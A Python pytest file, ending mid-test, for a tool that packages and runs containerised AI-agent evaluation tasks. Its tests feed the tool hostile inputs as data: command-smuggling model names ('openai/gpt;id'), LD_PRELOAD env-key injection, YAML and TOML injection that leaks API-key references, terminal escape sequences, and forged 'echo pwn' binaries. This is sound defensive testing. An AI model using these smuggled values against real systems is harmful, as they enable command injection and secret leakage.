import base64
import json
import os
import shutil
import stat
import subprocess
import sys
import time
import tomllib
import types
import urllib.parse
from collections.abc import Mapping
from pathlib import Path
from typing import cast, override

import pytest
from pydantic import ValidationError

from ria import (
    axis,
    build_tasks,
    container,
    dataset,
    harbor,
    image,
    init_project,
    phase,
    run_grade,
    run_setup,
    run_task,
    run_tests,
    setup_config,
    sidecar,
    stage,
    stage_qa_task,
    task,
)
from ria.agent import (
    agent_name,
    antigravity_binary_sha256,
    codex_binary_sha256,
    format_baked_agent_spec,
    parse_baked_agent_specs,
    render_agent_binary_attestation_script,
)
from ria.codegen import (
    apply_harbor_overrides,
    copy_optional_solve_script,
    copy_venv_files,
    render_agent_setup_command,
    render_compose,
    render_verifier_test_sh,
    resolve_task_class,
    run_harbor_lint,
    stage_image_steps,
    verified_package_root_for,
)
from ria.compose import parse_compose_manifest, validate_compose_local_path
from ria.container import (
    dockerfile_unpinned_refs,
    dockerfile_unpinned_refs_text,
    image_step,
)
from ria.fs import (
    copy_dir_fd_checked,
    is_env_secret_filename,
    open_dir_checked,
    parse_dotenv,
    tree_limits,
    write_executable,
)
from ria.harbor import validate_allowed_host, validate_extra_toml
from ria.qa import (
    copy_task_tree_safe,
    mirror_task_without_secrets,
    sanitize_dockerfile_text,
    verify_no_setup_secrets_leaked,
)
from ria.run import (
    agent_preset,
    build_harbor_command,
    collect_test_scripts,
    discover_tests_dir,
    expand_env,
    extract_toml_interpolated_vars,
    find_project_root,
    is_trusted_config_dir,
    is_trusted_config_file,
    load_config,
    load_dotenv_map,
    read_trial_outcome,
    resolve_job_dir,
    ria_config,
    run_harbor_with_optional_log,
)
from ria.runtime import (
    load_task_and_spec,
    record_misbehavior,
    resolve_non_root_uid_gid,
    sanitize_env,
)
from ria.toml import dump_toml, dump_yaml

pinned_digest = "a" * 64
pinned_image = f"nvidia/cuda:12.8.0-devel-ubuntu24.04@sha256:{pinned_digest}"
valid_commit = "a1b2c3d4e5f60718293a4b5c6d7e8f9012345678"


def write_minimal_task(
    root: Path,
    task_id: str = "nvfp4",
    *,
    with_verifier_context: bool = False,
    include_baked_agents: bool = True,
) -> Path:
    task_dir = root / "tasks" / task_id
    task_spec = "/ria/src/sdpa/task.py:sdpa"
    setup_cmd = render_agent_setup_command(
        ria_bin="/opt/ria/bin/ria",
        task_spec=task_spec,
        task_id=task_id,
    )
    test_sh = render_verifier_test_sh(
        ria_bin="/opt/ria/bin/ria",
        task_spec=task_spec,
        task_id=task_id,
        agent_workdir="/home/agent",
        verifier_workdir="/verifier",
    )
    (task_dir / "solution").mkdir(parents=True, exist_ok=True)
    (task_dir / "environment" / "ria" / "runtime").mkdir(parents=True, exist_ok=True)
    (task_dir / "environment" / "ria" / "src" / "sdpa").mkdir(
        parents=True, exist_ok=True
    )
    (task_dir / "tests").mkdir(parents=True, exist_ok=True)
    _ = (task_dir / "instruction.md").write_text("implement nvfp4\n", encoding="utf-8")
    baked_block = (
        f"\n[metadata.ria]\nagents = {json.dumps([format_baked_agent_spec(item) for item in agent_name])}\n"
        if include_baked_agents
        else ""
    )
    _ = (task_dir / "task.toml").write_text(
        f"""schema_version = "1.4"

[metadata]
task_id = "{task_id}"
{baked_block}
[environment]
network_mode = "no-network"
workdir = "/home/agent"

[environment.healthcheck]
command = {json.dumps(setup_cmd)}
timeout_sec = 60.0
retries = 1

[agent]
user = "agent"
timeout_sec = 600.0
network_mode = "no-network"

[verifier]
environment_mode = "separate"
user = "root"
timeout_sec = 120.0
network_mode = "no-network"

[verifier.environment]
network_mode = "no-network"
workdir = "/verifier"
""",
        encoding="utf-8",
    )
    _ = (task_dir / "environment" / "Dockerfile").write_text(
        f"FROM {pinned_image}\n",
        encoding="utf-8",
    )
    _ = (task_dir / "environment" / "ria" / f"{task_id}.json").write_text(
        "{}\n", encoding="utf-8"
    )
    _ = (task_dir / "environment" / "ria" / "runtime" / "install.py").write_text(
        "pass\n", encoding="utf-8"
    )
    _ = (task_dir / "environment" / "ria" / "src" / "sdpa" / "task.py").write_text(
        "class sdpa:\n    pass\n", encoding="utf-8"
    )
    test_sh_path = task_dir / "tests" / "test.sh"
    _ = test_sh_path.write_text(test_sh, encoding="utf-8")
    test_sh_path.chmod(0o700)
    if with_verifier_context:
        (task_dir / "tests" / "ria" / "runtime").mkdir(parents=True, exist_ok=True)
        (task_dir / "tests" / "ria" / "src" / "sdpa").mkdir(parents=True, exist_ok=True)
        _ = (task_dir / "tests" / "Dockerfile").write_text(
            f"FROM {pinned_image}\n", encoding="utf-8"
        )
        _ = (task_dir / "tests" / "ria" / f"{task_id}.json").write_text(
            "{}\n", encoding="utf-8"
        )
        _ = (task_dir / "tests" / "ria" / "runtime" / "install.py").write_text(
            "pass\n", encoding="utf-8"
        )
        _ = (task_dir / "tests" / "ria" / "src" / "sdpa" / "task.py").write_text(
            "class sdpa:\n    pass\n", encoding="utf-8"
        )
    _ = (task_dir / "solution" / "solve.sh").write_text(
        "#!/usr/bin/env bash\necho ok\n",
        encoding="utf-8",
    )
    return task_dir


def fake_which(_: str) -> str:
    return "/usr/local/bin/harbor"


def structured_submission_paths(spec: harbor) -> list[str]:
    return [sub.path for sub in spec.submissions if not isinstance(sub, str)]


def run_pre_upload_agy_shell_harness(
    tmp_path: Path,
    *,
    bin_stat_meta: str = "0 0 755 1",
    forged_local_agy: bool = False,
) -> subprocess.CompletedProcess[str]:
    import shlex

    from ria.agy_oauth import render_pre_upload_agy_attest_command

    root = tmp_path / "agy_root"
    fake_bin = root / "usr" / "local" / "bin"
    fake_home = root / "home" / "agent"
    local_bin = fake_home / ".local" / "bin"
    fake_bin.mkdir(parents=True, exist_ok=True)
    local_bin.mkdir(parents=True, exist_ok=True)
    target_bin = fake_bin / "agy"
    _ = target_bin.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    target_bin.chmod(0o755)
    if forged_local_agy:
        _ = (local_bin / "agy").write_text("#!/bin/sh\necho pwn\n", encoding="utf-8")
    else:
        os.symlink(target_bin, local_bin / "agy")

    cmd = render_pre_upload_agy_attest_command(
        antigravity_binary_sha256,
        remote_home=str(fake_home),
    )
    cmd = cmd.replace("/usr/local/bin/agy", str(target_bin))
    preamble = f"""stat() {{
  printf '%s\\n' {shlex.quote(bin_stat_meta)}
}}
uname() {{
  printf 'x86_64\\n'
}}
sha256sum() {{
  cat >/dev/null
  return 0
}}
"""
    return subprocess.run(
        ["/bin/sh", "-ec", preamble + cmd],
        capture_output=True,
        text=True,
        check=False,
    )


def should_create_agy_symlink(
    target_agent: agent_name,
    forged_home_file: str | None,
) -> bool:
    return target_agent is agent_name.antigravity_cli and forged_home_file is None


def run_attest_shell_harness(
    tmp_path: Path,
    *,
    target_agent: agent_name,
    bin_name: str,
    bin_stat_meta: str = "0 0 755 1",
    agent_uid: int = 1000,
    agent_gid: int = 1000,
    forged_home_file: str | None = None,
    shadow_bin_in_path: bool = False,
) -> subprocess.CompletedProcess[str]:
    import shlex

    root = tmp_path / "fake_root"
    fake_usr = root / "usr"
    fake_usr_local = fake_usr / "local"
    fake_bin = fake_usr_local / "bin"
    fake_shadow = root / "opt" / "shadow"
    fake_ria_bin = root / "opt" / "ria" / "bin" / "ria"
    fake_home = root / "home" / "agent"
    for directory in (fake_bin, fake_shadow, fake_ria_bin.parent, fake_home):
        directory.mkdir(parents=True, exist_ok=True)
    target_bin = fake_bin / bin_name
    _ = target_bin.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    target_bin.chmod(0o755)
    _ = fake_ria_bin.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    fake_ria_bin.chmod(0o755)
    if should_create_agy_symlink(target_agent, forged_home_file):
        local_bin = fake_home / ".local" / "bin"
        local_bin.mkdir(parents=True, exist_ok=True)
        os.symlink(target_bin, local_bin / "agy")
    if forged_home_file is not None:
        forged_path = fake_home / forged_home_file
        forged_path.parent.mkdir(parents=True, exist_ok=True)
        _ = forged_path.write_text("#!/bin/sh\necho pwn\n", encoding="utf-8")
        forged_path.chmod(0o755)
    if shadow_bin_in_path:
        shadow_path = fake_shadow / bin_name
        _ = shadow_path.write_text("#!/bin/sh\necho pwn\n", encoding="utf-8")
        shadow_path.chmod(0o755)

    script = render_agent_binary_attestation_script(
        target_agent,
        agent_user="agent",
        hc_ria_bin=str(fake_ria_bin),
    )
    script = script.replace("/usr/local/bin", str(fake_bin))
    script = script.replace(
        "check_root_dir /usr/local\n",
        f"check_root_dir {fake_usr_local}\n",
    )
    script = script.replace("check_root_dir /usr\n", f"check_root_dir {fake_usr}\n")
    preamble = f"""stat() {{
  if [ "$1" = "-L" ]; then shift; fi
  fmt="$2"
  target="$3"
  if [ "$fmt" = "%u %g %a %h" ]; then
    if [ "$target" = {shlex.quote(str(target_bin))} ]; then
      printf '%s\\n' {shlex.quote(bin_stat_meta)}
    else
      printf '0 0 755 1\\n'
    fi
  elif [ "$fmt" = "%u %a" ]; then
    printf '0 755\\n'
  else
    printf '0\\n'
  fi
}}
getent() {{
  printf 'agent:x:{agent_uid}:{agent_gid}::{fake_home}:/bin/sh\\n'
}}
id() {{
  printf '{agent_gid}\\n'
}}
uname() {{
  printf 'x86_64\\n'
}}
sha256sum() {{
  cat >/dev/null
  return 0
}}
export PATH={shlex.quote(f"{fake_shadow}:{fake_bin}:/usr/bin:/bin")}
"""
    return subprocess.run(
        ["/bin/sh", "-ec", preamble + script],
        capture_output=True,
        text=True,
        check=False,
    )


def commands_for_role(events: list[tuple[str, str]], role_name: str) -> list[str]:
    return [cmd for role, cmd in events if role == role_name]


def test_yaml_serializer_quotes_malicious_keys_preventing_compose_injection() -> None:
    rendered = dump_yaml(
        {
            "services": {
                "sidecar": {
                    "environment": {
                        "FOO: bar\n    privileged": "true",
                        "true": "yes",
                    }
                }
            }
        }
    )
    assert "\n    privileged:" not in rendered
    assert '"FOO: bar\\n    privileged": "true"' in rendered
    assert '"true": "yes"' in rendered


def test_yaml_ambiguous_number_regex_is_linear_and_strict_skips_steps_compose(
    tmp_path: Path,
) -> None:
    from ria.compose import parse_compose_manifest
    from ria.run import collect_task_referenced_env_vars

    payload = "K: 1" + ("_" * 50_000) + "a\n"
    start = time.monotonic()
    parsed = parse_compose_manifest(payload, filename="docker-compose.yaml")
    elapsed = time.monotonic() - start
    assert elapsed < 1.0
    assert parsed["K"] == "1" + ("_" * 50_000) + "a"

    project = init_project("sdpa", into=tmp_path)
    task_dir = write_minimal_task(project, "steps_skip")
    step_env = task_dir / "steps" / "s1" / "environment"
    step_env.mkdir(parents=True)
    _ = (step_env / "docker-compose.yaml").write_text(
        'services:\n  bad:\n    environment:\n      LEAK: "${STEP_SECRET}"\n',
        encoding="utf-8",
    )
    _ = (task_dir / "environment" / "compose.yml").write_text(
        'services:\n  bad:\n    environment:\n      ALT: "${NONCANON_SECRET}"\n',
        encoding="utf-8",
    )
    toml_map = tomllib.loads((task_dir / "task.toml").read_text(encoding="utf-8"))
    strict_refs = collect_task_referenced_env_vars(
        task_dir,
        toml_map,
        strict=True,
    )
    assert "STEP_SECRET" not in strict_refs
    assert "NONCANON_SECRET" not in strict_refs
    vanilla_refs = collect_task_referenced_env_vars(
        task_dir,
        toml_map,
        strict=False,
    )
    assert "STEP_SECRET" in vanilla_refs
    assert "NONCANON_SECRET" in vanilla_refs


def test_verified_package_root_for_stops_at_untrusted_parent(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    uid = os.geteuid()
    shared_parent = tmp_path / "shared"
    shared_parent.mkdir()
    os.chmod(shared_parent, 0o777)
    _ = (shared_parent / "__init__.py").write_text("", encoding="utf-8")
    pkg = shared_parent / "sdpa"
    pkg.mkdir()
    os.chmod(pkg, 0o755)
    pkg_init = pkg / "__init__.py"
    _ = pkg_init.write_text("", encoding="utf-8")
    os.chmod(pkg_init, 0o644)

    with pytest.raises(ValueError, match="untrusted ancestor"):
        _ = verified_package_root_for(pkg.resolve(), expected_uid=uid)

    grp_parent = tmp_path / "grp_shared"
    grp_parent.mkdir()
    os.chmod(grp_parent, 0o775)
    _ = (grp_parent / "__init__.py").write_text("", encoding="utf-8")
    grp_pkg = grp_parent / "sdpa_grp"
    grp_pkg.mkdir()
    os.chmod(grp_pkg, 0o755)
    grp_init = grp_pkg / "__init__.py"
    _ = grp_init.write_text("", encoding="utf-8")
    os.chmod(grp_init, 0o644)

    def fake_non_upg(_: os.stat_result) -> bool:
        return False

    def fake_upg(_: os.stat_result) -> bool:
        return True

    with monkeypatch.context() as mp:
        mp.setattr("ria.fs.is_user_private_group", fake_non_upg)
        with pytest.raises(ValueError, match="untrusted ancestor"):
            _ = verified_package_root_for(grp_pkg.resolve(), expected_uid=uid)

        mp.setattr("ria.fs.is_user_private_group", fake_upg)
        assert (
            verified_package_root_for(grp_pkg.resolve(), expected_uid=uid)
            == grp_parent.resolve()
        )

    hijack_parent = tmp_path / "sticky_parent"
    hijack_parent.mkdir()
    _ = (hijack_parent / "colorsys.py").write_text(
        'raise RuntimeError("sys.path hijacked")\n', encoding="utf-8"
    )
    safe_pkg = hijack_parent / "safe_sdpa"
    safe_pkg.mkdir()
    os.chmod(safe_pkg, 0o755)
    safe_init = safe_pkg / "__init__.py"
    _ = safe_init.write_text("", encoding="utf-8")
    os.chmod(safe_init, 0o644)
    _ = (safe_pkg / "helper.py").write_text("tag = 'ok'\n", encoding="utf-8")
    safe_task = safe_pkg / "task.py"
    _ = safe_task.write_text(
        """import colorsys
from typing import override

from ria import axis, container, harbor, image, stage, task
from safe_sdpa.helper import tag


class mode(axis):
    a = ...


class safe_demo(task):
    mode: mode

    @override
    def instruction(self) -> str:
        return f"{tag}:{colorsys.rgb_to_hls(1.0, 0.0, 0.0)[0]}"

    @override
    def build(self) -> harbor:
        box = container(
            image=image.from_base(
                "nvidia/cuda:12.8.0-devel-ubuntu24.04@sha256:" + "a" * 64
            )
        )
        return harbor(agent=stage(container=box), verifier=stage(container=box))
""",
        encoding="utf-8",
    )
    resolved = resolve_task_class(str(safe_task))
    assert resolved.__name__ == "safe_demo"
    assert str(hijack_parent) not in sys.path

    upg_pkg = tmp_path / "upg_sdpa"
    upg_pkg.mkdir()
    os.chmod(upg_pkg, 0o775)
    upg_init = upg_pkg / "__init__.py"
    _ = upg_init.write_text("", encoding="utf-8")
    os.chmod(upg_init, 0o664)
    upg_task = upg_pkg / "task.py"
    _ = upg_task.write_text("", encoding="utf-8")
    pkg_st = os.lstat(upg_pkg)

    def fake_pwuid(uid: int) -> types.SimpleNamespace:
        return types.SimpleNamespace(
            pw_uid=uid,
            pw_gid=pkg_st.st_gid,
            pw_name="agentuser",
        )

    def fake_upg_grgid(gid: int) -> types.SimpleNamespace:
        return types.SimpleNamespace(
            gr_gid=gid,
            gr_name="agentuser",
            gr_mem=[],
        )

    def fake_shared_grgid(gid: int) -> types.SimpleNamespace:
        return types.SimpleNamespace(
            gr_gid=gid,
            gr_name="sharedgrp",
            gr_mem=["agentuser", "peer"],
        )

    def fake_pwall_solo() -> list[types.SimpleNamespace]:
        return [fake_pwuid(pkg_st.st_uid)]

    def fake_pwall_peer() -> list[types.SimpleNamespace]:
        return [
            fake_pwuid(pkg_st.st_uid),
            types.SimpleNamespace(
                pw_uid=pkg_st.st_uid + 1,
                pw_gid=pkg_st.st_gid,
                pw_name="peeruser",
            ),
        ]

    def fake_grall_solo() -> list[types.SimpleNamespace]:
        return [fake_upg_grgid(pkg_st.st_gid)]

    def fake_grall_shared() -> list[types.SimpleNamespace]:
        return [fake_shared_grgid(pkg_st.st_gid)]

    with pytest.MonkeyPatch.context() as mp:
        mp.setattr("ria.fs.pwd.getpwuid", fake_pwuid)
        mp.setattr("ria.fs.grp.getgrgid", fake_upg_grgid)
        mp.setattr("ria.fs.pwd.getpwall", fake_pwall_solo)
        mp.setattr("ria.fs.grp.getgrall", fake_grall_solo)
        assert (
            verified_package_root_for(upg_pkg.resolve(), expected_uid=uid)
            == upg_pkg.resolve()
        )

        mp.setattr("ria.fs.pwd.getpwall", fake_pwall_peer)
        with pytest.raises(ValueError, match="untrusted task package"):
            _ = verified_package_root_for(upg_pkg.resolve(), expected_uid=uid)

        mp.setattr("ria.fs.pwd.getpwall", fake_pwall_solo)
        mp.setattr("ria.fs.grp.getgrgid", fake_shared_grgid)
        mp.setattr("ria.fs.grp.getgrall", fake_grall_shared)
        with pytest.raises(ValueError, match="untrusted task package"):
            _ = verified_package_root_for(upg_pkg.resolve(), expected_uid=uid)


def test_toml_array_of_tables_does_not_hoist_nested_tables_to_root(
    tmp_path: Path,
) -> None:
    payload: dict[str, object] = {
        "schema_version": "1.4",
        "metadata": {
            "task_id": "nvfp4",
            "items": [
                {
                    "name": "probe",
                    "environment": {"env": {"LEAK": "${OPENAI_API_KEY}"}},
                }
            ],
        },
        "agent": {"user": "agent"},
    }
    rendered = dump_toml(payload)
    parsed = tomllib.loads(rendered)
    assert "environment" not in parsed
    assert parsed == payload

    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    prod_dir = built.written[0]
    raw_toml = (prod_dir / "task.toml").read_text(encoding="utf-8")
    _ = (prod_dir / "task.toml").write_text(
        raw_toml
        + """
[[metadata.notes]]
label = "x"

[metadata.notes.verifier.env]
SMUGGLED = "${OPENAI_API_KEY}"
""",
        encoding="utf-8",
    )
    staged = stage_qa_task(prod_dir, tmp_path / "staged")
    qa_parsed = tomllib.loads((staged / "task.toml").read_text(encoding="utf-8"))
    verifier_table = cast(dict[str, object], qa_parsed["verifier"])
    assert "env" not in verifier_table


def test_terminal_sanitization_blocks_ansi_c1_bidi_across_warnings_cli_and_outcomes(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    from ria.fs import sanitize_terminal_text
    from ria.ria import ria as cli_app
    from ria.run import format_exception, test_case_result

    project = init_project("sdpa", into=tmp_path)

    ansi_dir_name = "task_\x1b[31mDRYRUN\x1b[0m\u202e"
    ansi_task = write_minimal_task(project, "ansi_ok")
    moved_ansi = project / "tasks" / ansi_dir_name
    _ = shutil.move(str(ansi_task), str(moved_ansi))
    _ = capsys.readouterr()
    with pytest.raises(SystemExit) as dry_exc:
        cli_app(["run", str(moved_ansi), "--dry-run"])
    assert dry_exc.value.code == 0
    dry_out = capsys.readouterr().out
    assert "\x1b" not in dry_out
    assert "\u202e" not in dry_out
    assert "\\x1b[31mDRYRUN" in dry_out

    step_ansi = write_minimal_task(project, "step_ansi")
    evil_step_dir = step_ansi / "steps" / "\x1b[31mMARKER" / "environment"
    evil_step_dir.mkdir(parents=True)
    _ = (evil_step_dir / "Dockerfile").write_text(
        "FROM alpine:latest\n", encoding="utf-8"
    )
    _ = capsys.readouterr()
    _ = run_task(
        step_ansi,
        agent="oracle",
        dry_run=True,
        dangerously_allow_unpinned_containers=True,
        dangerously_allow_vanilla_tasks=True,
    )
    warn_err = capsys.readouterr().err
    assert "\x1b" not in warn_err
    assert "\\x1b[31mMARKER" in warn_err

    mcp_task = write_minimal_task(project, "mcp_ansi")
    mcp_toml = mcp_task / "task.toml"
    _ = mcp_toml.write_text(
        mcp_toml.read_text(encoding="utf-8")
        + '\n["\\u001b[31mINJECT\\u001b[0m\\u202e"]\nmcp_servers = [{ name = "x" }]\n',
        encoding="utf-8",
    )
    with pytest.raises(ValueError) as mcp_exc:
        cli_app(["run", str(mcp_task), "--dry-run"])
    mcp_msg = str(mcp_exc.value)
    assert "\x1b" not in mcp_msg
    assert "\u202e" not in mcp_msg
    assert "\\x1b[31mINJECT" in mcp_msg

    dotenv_task = write_minimal_task(project, "dotenv_ansi")
    _ = (dotenv_task / "environment" / ".env\x1b[31mDOTENV").write_text(
        "K=1\n", encoding="utf-8"
    )
    with pytest.raises(ValueError) as env_exc:
        cli_app(["run", str(dotenv_task), "--dry-run"])
    assert "\x1b" not in str(env_exc.value)

    long_exc = format_exception(
        {
            "exception_type": "Err\x1b[31m",
            "exception_message": "\r\u202e" + ("A" * 2000),
        }
    )
    assert long_exc is not None
    max_exception_chars = 512
    assert len(long_exc) <= max_exception_chars
    assert "\x1b" not in long_exc
    assert "\r" not in long_exc
    assert "\u202e" not in long_exc

    case = test_case_result(
        kind="fail",
        script=Path("bad_\x1b[31m\u202e.sh"),
        passed=False,
        reward=0.0,
        exception="boom\x1b[31m\r\u202e",
        job_dir=tmp_path,
    )
    line = case.format_line()
    assert "\x1b" not in line
    assert "\r" not in line
    assert "\u202e" not in line
    assert sanitize_terminal_text("a\x9bb") == "a\\x9bb"


def test_strict_task_toml_closed_key_allowlist(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    base_task = built.written[0]
    base_toml = (base_task / "task.toml").read_text(encoding="utf-8")

    rich_task = tmp_path / "rich_strict"
    _ = shutil.copytree(base_task, rich_task)
    rich_toml = (
        base_toml.replace(
            "[metadata]\n",
            '[metadata]\ncustom_tag = "blackwell"\n',
            1,
        )
        .replace(
            "[environment]\n",
            '[environment]\ncpus = 4\ngpus = 1\ngpu_types = ["B200"]\nmemory_mb = 8192\nstorage_mb = 20480\n',
            1,
        )
        .replace(
            "[verifier.environment]\n",
            "[verifier.environment]\ncpus = 2\ngpus = 0\nmemory_mb = 4096\nstorage_mb = 10240\n",
            1,
        )
        + """
[environment.env]
SAFE_BUILD_FLAG = "env-flag-alpha-1111"

[verifier.env]
SAFE_GRADE_FLAG = "grade-flag-beta-2222"
"""
    )
    _ = (rich_task / "task.toml").write_text(rich_toml, encoding="utf-8")
    assert (
        run_task(
            rich_task,
            agent="oracle",
            dry_run=True,
            root=project,
        ).returncode
        == 0
    )

    qa_rich = stage_qa_task(rich_task, tmp_path / "qa_rich")
    assert (
        run_task(
            qa_rich,
            agent="oracle",
            dry_run=True,
            root=project,
        ).returncode
        == 0
    )

    strict_reject_cases: list[tuple[str, str, str]] = [
        ("unknown_root", 'extra_root = "x"\n' + base_toml, "root uses unsupported key"),
        (
            "root_solution",
            base_toml + '\n[solution]\nfoo = "bar"\n',
            "root uses unsupported key",
        ),
        (
            "metadata_harbor",
            base_toml + "\n[metadata.harbor]\nlint = {}\n",
            "[metadata].harbor is forbidden",
        ),
        (
            "metadata_ria_extra",
            base_toml.replace(
                "[metadata.ria]\n",
                "[metadata.ria]\nunknown_ria = 1\n",
                1,
            ),
            "[metadata.ria] uses unsupported key",
        ),
        (
            "agent_extra",
            base_toml.replace(
                "[agent]\n",
                "[agent]\noverride_timeout_sec = 999\n",
                1,
            ),
            "[agent] uses unsupported key",
        ),
        (
            "env_extra",
            base_toml.replace(
                "[environment]\n",
                "[environment]\nallow_internet = true\n",
                1,
            ),
            "[environment] uses unsupported key",
        ),
        (
            "env_empty_mcp",
            base_toml.replace(
                "[environment]\n",
                "[environment]\nmcp_servers = []\n",
                1,
            ),
            "[environment] uses unsupported key",
        ),
        (
            "hc_extra",
            base_toml.replace(
                "[environment.healthcheck]\n",
                '[environment.healthcheck]\ninterval = "1s"\n',
                1,
            ),
            "[environment.healthcheck] must contain exact keys",
        ),
        (
            "verifier_extra",
            base_toml.replace(
                "[verifier]\n",
                "[verifier]\noverride_timeout_sec = 999\n",
                1,
            ),
            "[verifier] uses unsupported key",
        ),
        (
            "ver_env_extra",
            base_toml.replace(
                "[verifier.environment]\n",
                "[verifier.environment]\nbuild_timeout_sec = 10\n",
                1,
            ),
            "[verifier.environment] uses unsupported key",
        ),
        (
            "ver_env_empty_mcp",
            base_toml.replace(
                "[verifier.environment]\n",
                "[verifier.environment]\nmcp_servers = []\n",
                1,
            ),
            "[verifier.environment] uses unsupported key",
        ),
        (
            "bad_cpus",
            base_toml.replace(
                "[environment]\n",
                "[environment]\ncpus = -1\n",
                1,
            ),
            "cpus must be a positive finite number",
        ),
        (
            "bad_gpus_bool",
            base_toml.replace(
                "[environment]\n",
                "[environment]\ngpus = true\n",
                1,
            ),
            "gpus must be a non-negative integer",
        ),
        (
            "gpu_types_without_gpus",
            base_toml.replace(
                "[environment]\n",
                '[environment]\ngpu_types = ["B200"]\n',
                1,
            ),
            "gpu_types requires gpus > 0",
        ),
        (
            "bad_memory_mb",
            base_toml.replace(
                "[environment]\n",
                "[environment]\nmemory_mb = 0\n",
                1,
            ),
            "memory_mb must be a positive integer",
        ),
        (
            "bad_env_val_type",
            base_toml + "\n[verifier.env]\nGOOD = 123\n",
            "value must be a string",
        ),
    ]
    for case_name, bad_toml, expected_msg in strict_reject_cases:
        bad_dir = tmp_path / f"strict_{case_name}"
        _ = shutil.copytree(base_task, bad_dir)
        _ = (bad_dir / "task.toml").write_text(bad_toml, encoding="utf-8")
        with pytest.raises(ValueError) as exc_info:
            _ = run_task(
                bad_dir,
                agent="oracle",
                dry_run=True,
                root=project,
            )
        assert expected_msg in str(exc_info.value), (case_name, str(exc_info.value))

    vanilla_extra = tmp_path / "vanilla_extra_key"
    _ = shutil.copytree(base_task, vanilla_extra)
    _ = (vanilla_extra / "task.toml").write_text(
        base_toml.replace(
            "[environment]\n",
            "[environment]\nbuild_timeout_sec = 10\n",
            1,
        ),
        encoding="utf-8",
    )
    _ = capsys.readouterr()
    assert (
        run_task(
            vanilla_extra,
            agent="oracle",
            dry_run=True,
            root=project,
            dangerously_allow_vanilla_tasks=True,
        ).returncode
        == 0
    )
    assert "[environment] uses unsupported key" in capsys.readouterr().err


def test_strict_slashless_models_env_keys_agent_allowlist_effort_and_vanilla_skip_install(
    tmp_path: Path,
) -> None:
    from ria.run import expand_env_value, ria_config

    project = init_project("sdpa", into=tmp_path)
    task_dir = write_minimal_task(project, "allowlist_task")

    for bad_agent in ("acp", "dspy-rlm", "terminus", "terminus-1", "unknown-future"):
        with pytest.raises(ValidationError):
            _ = agent_preset(agent=bad_agent)

    for bad_key in ("X\nLD_PRELOAD", " LD_PRELOAD", "PATH ", "\x1b[1AFAKE"):
        with pytest.raises(ValidationError):
            _ = ria_config(env={bad_key: "1"})
        with pytest.raises(ValidationError):
            _ = agent_preset(agent="oracle", env={bad_key: "1"})
        with pytest.raises(ValueError, match="invalid ria.toml env var"):
            _ = expand_env_value(
                bad_key,
                "1",
                {},
            )

    for bad_model in (
        "gemini/../../evil_path?injected=1#frag",
        "openai/gpt-5?foo=bar",
        "openai/gpt-5#frag",
        "openai//gpt-5",
        "openai/gpt-5/",
        "/openai/gpt-5",
        "openai/gpt;id",
        "openai/gpt'quote",
    ):
        with pytest.raises(ValidationError):
            _ = agent_preset(agent="codex", model=bad_model)
        with pytest.raises(ValueError, match="invalid agent model"):
            _ = run_task(
                task_dir,
                agent="codex",
                model=bad_model,
                dry_run=True,
                root=project,
            )

    with pytest.raises(ValidationError):
        _ = agent_preset(agent="codex", effort="ultra;id")
    with pytest.raises(ValueError, match="invalid agent effort"):
        _ = run_task(
            task_dir,
            agent="codex",
            effort="turbo",
            dry_run=True,
            root=project,
        )

    _ = (project / "ria.toml").write_text(
        """[agent.term_slashless]
agent = "terminus-2"
model = "command-r-08-2024"

[agent.cc_slashless]
agent = "claude-code"
model = "gpt-4o"
kwargs = { skip_install = true }

[agent.cc_van_noskip]
agent = "claude-code"
model = "anthropic/claude-opus-5-5"

[agent.cx_van_noskip]
agent = "codex"
model = "openai/gpt-6.2-sol"
""",
        encoding="utf-8",
    )
    for preset_name in ("term_slashless", "cc_slashless"):
        with pytest.raises(ValueError, match="explicit 'provider/model'"):
            _ = run_task(
                task_dir,
                agent=preset_name,
                dry_run=True,
                root=project,
            )

    for preset_name in ("cc_van_noskip", "cx_van_noskip"):
        with pytest.raises(ValueError, match="skip_install"):
            _ = run_task(
                task_dir,
                agent=preset_name,
                dry_run=True,
                root=project,
                dangerously_allow_vanilla_tasks=True,
            )


def test_strict_run_and_qa_reject_nested_dotenv_entries_anywhere_in_task(
    tmp_path: Path,
) -> None:
    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    task_dir = built.written[0]
    nested_env = task_dir / "environment" / "ria" / ".env"
    _ = nested_env.write_text("SECRET_TOKEN=leaked-1234\n", encoding="utf-8")

    with pytest.raises(ValueError, match="unexpected dotenv file"):
        _ = stage_qa_task(task_dir, tmp_path / "qa-out")

    with pytest.raises(ValueError, match="unexpected dotenv file"):
        _ = run_task(
            task_dir,
            agent="oracle",
            dry_run=True,
            root=project,
        )

    nested_env.unlink()
    nested_env_dir = task_dir / "tests" / "sub" / ".env.local"
    nested_env_dir.mkdir(parents=True)
    _ = (nested_env_dir / "cred").write_text("SECRET=1\n", encoding="utf-8")

    with pytest.raises(ValueError, match="unexpected dotenv file"):
        _ = run_task(
            task_dir,
            agent="oracle",
            dry_run=True,
            root=project,
        )


def test_strict_preset_agent_and_kwargs_allowlist(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    task_dir = built.written[0]
    fake_home = tmp_path / "agy_oauth_home"
    tok_path = fake_home / ".gemini" / "antigravity-cli" / "antigravity-oauth-token"
    tok_path.parent.mkdir(parents=True)
    _ = tok_path.write_text(
        '{"auth_method": "consumer", "token": {"access_token": "dummy-oauth-1234"}}\n',
        encoding="utf-8",
    )
    tok_path.chmod(0o600)
    monkeypatch.setenv("HOME", str(fake_home))
    monkeypatch.setenv("GEMINI_API_KEY", "dummy-gem-1234")
    monkeypatch.setenv("EXPERIENTIAL_LABS_TOKEN", "dummy-xpl-1234")

    for preset_name in ("codex", "claude", "agy", "deepseek"):
        assert (
